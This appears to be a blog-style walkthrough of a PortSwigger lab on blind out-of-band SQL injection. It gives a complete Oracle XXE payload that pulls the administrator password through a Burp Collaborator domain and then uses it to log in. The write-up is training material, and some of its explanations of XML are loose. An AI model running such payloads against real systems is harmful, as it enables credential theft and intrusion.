Hello 


Today we are going to continuing about technique in previous lab of blind SQL injection.  in this lab We will pull the data from the database.



Blind SQL injection with out-of-band interaction is a technique used when the application is not returning the results of the injected SQL query in the application's response. It involves triggering an out-of-band interaction, such as a DNS or HTTP request, to exfiltrate data from the database.

This technique can be used when the application is blind to the injected SQL. In this scenario, the application may not return any errors or data in response to a SQL injection attempt.

Blind SQL injection with out-of-band interaction can be useful in scenarios where traditional SQL injection techniques are not effective, and can be used to retrieve sensitive information, such as usernames, passwords, or other secrets from the database. ok now let's start.



****



in the same type of out of band SQL injection attack. it happens when application use XML to transmit data between application and browser.

what is XML?
stands for Extensible Markup language. this is programming language such as html but the core difference between them is XML using for store data and transmit data between application and browser. but html using to display data on browser.

The XML is like the JSON, and with the advent of the JSON, the XML began to disappear.

The HTML consists of predefined tags, which means predefined or reserved tags, and you use them like (dev, strong, head), but the XML you name the tag at your convenience, and it is preferable that its name describes the data inside the tag.

there's something called (entity) Inside it stores a value and you can call it in many different places inside the XML Document, and the Entity is defined in a specific place, which is the DTD.

DTD = Document Type Definition

We said that the Entity is like the variable, but it differs in that it not only stores a value that you just put in, but you can store a value from the Local file, or from an external site, and this is called External Entity, and this causes many attacks.

The problem is with the Entity, and the one that causes the XXE vulnerability is the Attribute called SYSTEM, which in turn tells the Entity that its data will be obtained from a local file or remote source in general, and this is an example of the weak code that you can exploit.

Definition of XXE vulnerability?
It is a vulnerability that occurs when Entity takes its value or data from a file on the server or from an external site. Therefore, here I can change the file name and display the content of another file or display an external site other than the one in the original code. This will make the server with the XML file on it send a request to an external server, and thus an SSRF attack will occur.







****


preparing the lab




open cheat-cheat https://portswigger.net/web-security/sql-injection/cheat-sheet 

this cheat-cheat collectively contain the most of queries of SQL injection. and we can use it in real life testing. 






- in real life testing We will check for every parameter we meet during the test. port swigger facilitate process and detect tracking id to be vulenrable 
send request to repeater:





![1](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/248e33ac-9d34-4cf6-a88f-003e35a40b59)




now start testing:




****



- When do we use this technique?

Blind Out-of-band SQL Injection vulnerabilities are used when the vulnerable web application does not return the result of a query or the application returns the same result for both True and False conditions. an attacker can use out-of-band channels, such as DNS or HTTP requests, to exfiltrate sensitive data. This technique is useful when traditional in-band techniques like Boolean-based or Time-based SQL injection are not possible due to restrictions on the target web application.




****






open cheat-cheat and go to DNS lookup with data exfiltration then choose oracle. 


![2](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/6bb85ef3-9208-4d3a-af4b-de0cf58d27f6)


we will edit on this query. move it to notepad





****




the next this of editing is burp collaborator this act as external server and attacker can control it. it happen by add query and inside query add collaborator link and response of server will send to collaborator log. it has sensitive information such as password of username. 


now go to burp collaborator :


![3](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/653ed7d0-9d25-4be6-8061-9aff0ea2f0c6)




and press on copy to clipboard. you will get the link collaborator link. add that link to notepad beside the query of sql.




****




now it's time for editing the query to get the password of administrator user. query will be as following:




'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.39at9e2to3g09g5xrjqlc6furlxhld92.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--


- Explain: 
1) start break syntax of query by add single quote (').
 
2) UNION to combines the results of two or more SELECT statements into a single table of all the rows from each SELECT statement.SELECT to retrieve data from one or more tables within an SQL database. It allows you to specify which columns to retrieve, which table or tables to retrieve from, and optional WHERE conditions to filter the results.

3) EXTRACTVALUE this is an XML function that returns data from an XML document. note that there are difference between their EXTRACTVALUE and entity. The main difference between EXTRACTVALUE and entity references is that EXTRACTVALUE is an SQL/XML function used to extract data from an XML document, whereas entity references are used in XML to represent specific characters or symbols.

4) xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.39at9e2to3g09g5xrjqlc6furlxhld92.oastify.com/">+%25remote%3b]>') is an XML document that is being created on the fly. The document contains an external entity reference %remote; which points to a URL that contains the encoded password of the database's administrator. This entity reference is expanded by EXTRACTVALUE() to retrieve the actual password.

5) FROM+dual is type of syntax of oracle database the original SQL query with the malicious code.


6) -- indicates the start of a comment that causes the rest of the original query to be ignored.


****




now send the request and see what happened :




![4](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/4db64074-a5f1-47b3-9697-ccfee2833bc9)




look it the log it contains password of administrator user. 


**** 




now login with administrator user with password 




![5](https://github.com/KA4KA4/PortSwigger-SQL-injection-Labs/assets/101402676/352577d0-8b82-4c4b-b283-8a584af6964c)





we solved the lab . thank you 🥇 